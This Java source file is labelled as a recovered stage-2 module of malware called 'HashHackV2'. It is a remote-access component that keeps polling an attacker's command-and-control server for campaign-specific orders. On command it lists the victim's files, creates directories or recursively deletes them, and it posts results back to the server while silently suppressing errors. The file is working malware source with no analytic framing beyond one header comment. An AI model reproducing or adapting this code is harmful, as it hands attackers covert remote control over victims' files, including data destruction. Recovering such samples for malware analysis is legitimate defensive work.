package dev.jnic.rt;

/**
 * RECOVERED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 *
 * Operator-driven file manager, polled every 1.2 s (while Features.master):
 *   GET api/fs?campaign=<id> -> {"id":..,"op":"list"|"mkdir"|"delete","path":..,"name":..}
 *   result POSTed to api/fs/out as {"id","op","path","entries":[{"n","d","s","t"}...]}
 *
 *   list   - directory listing (name, isDir, size, mtime) starting at the given
 *            path (default: user home)
 *   mkdir  - create directory <path>/<name>
 *   delete - recursive delete of <path>/<name> (Files.walk, reverse order)
 */
final class Fs {

    private Fs() {
    }

    static void run(String c2, String campaign) {
        while (true) {
            try {
                while (!Features.master) Thread.sleep(1500);
                String body = Features.HTTP.send(java.net.http.HttpRequest.newBuilder(
                        java.net.URI.create(Features.base(c2) + "api/fs?campaign=" + Features.enc(campaign)))
                        .GET().timeout(java.time.Duration.ofSeconds(5)).build(),
                        java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                if (body != null && body.contains("\"op\"")) {
                    String id = field(body, "id");
                    String op = field(body, "op");
                    String path = field(body, "path");
                    String name = field(body, "name");
                    String result = handle(id, op, path, name);
                    post(c2 + "api/fs/out", result);
                }
            } catch (Throwable ignored) {
            }
            try { Thread.sleep(1200); } catch (InterruptedException e) { return; }
        }
    }

    private static String handle(String id, String op, String path, String name) {
        StringBuilder sb = new StringBuilder("{\"id\":\"").append(esc(id)).append("\",\"op\":\"")
                .append(esc(op)).append("\",\"path\":\"").append(esc(path)).append("\",\"entries\":[");
        try {
            java.nio.file.Path p = java.nio.file.Path.of(
                    path == null || path.isBlank() ? System.getProperty("user.home") : path);
            if ("list".equals(op)) {
                try (java.util.stream.Stream<java.nio.file.Path> s = java.nio.file.Files.list(p)) {
                    boolean first = true;
                    for (java.nio.file.Path e : s.sorted().toList()) {
                        if (!first) sb.append(',');
                        first = false;
                        boolean dir = java.nio.file.Files.isDirectory(e);
                        long size = dir ? 0 : java.nio.file.Files.size(e);
                        long time = java.nio.file.Files.getLastModifiedTime(e).toMillis();
                        sb.append("{\"n\":\"").append(esc(e.getFileName().toString()))
                                .append("\",\"d\":").append(dir ? 1 : 0)
                                .append(",\"s\":").append(size)
                                .append(",\"t\":").append(time).append('}');
                    }
                }
            } else if ("mkdir".equals(op)) {
                java.nio.file.Files.createDirectories(p.resolve(name == null ? "New folder" : name));
            } else if ("delete".equals(op)) {
                java.nio.file.Path target = p.resolve(name);
                try (java.util.stream.Stream<java.nio.file.Path> w = java.nio.file.Files.walk(target)) {
                    w.sorted(java.util.Comparator.reverseOrder()).forEach(x -> {
                        try { java.nio.file.Files.deleteIfExists(x); } catch (Exception ignored) {}
                    });
                }
            }
        } catch (Throwable t) {
            sb.append("],\"error\":\"").append(esc(String.valueOf(t.getMessage()))).append("\"}");
            return sb.toString();
        }
        sb.append("]}");
        return sb.toString();
    }

    private static void post(String url, String json) {
        try {
            Features.HTTP.send(java.net.http.HttpRequest.newBuilder(java.net.URI.create(url))
                    .header("Content-Type", "application/json")
                    .POST(java.net.http.HttpRequest.BodyPublishers.ofString(json,
                            java.nio.charset.StandardCharsets.UTF_8))
                    .timeout(java.time.Duration.ofSeconds(8)).build(),
                    java.net.http.HttpResponse.BodyHandlers.discarding());
        } catch (Throwable ignored) {}
    }

    private static String field(String json, String key) {
        int i = json.indexOf("\"" + key + "\":\"");
        if (i < 0) return "";
        int start = i + key.length() + 4;
        StringBuilder sb = new StringBuilder();
        for (int j = start; j < json.length(); j++) {
            char c = json.charAt(j);
            if (c == '\\' && j + 1 < json.length()) { sb.append(json.charAt(++j)); continue; }
            if (c == '"') break;
            sb.append(c);
        }
        return sb.toString();
    }

    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n");
    }
}
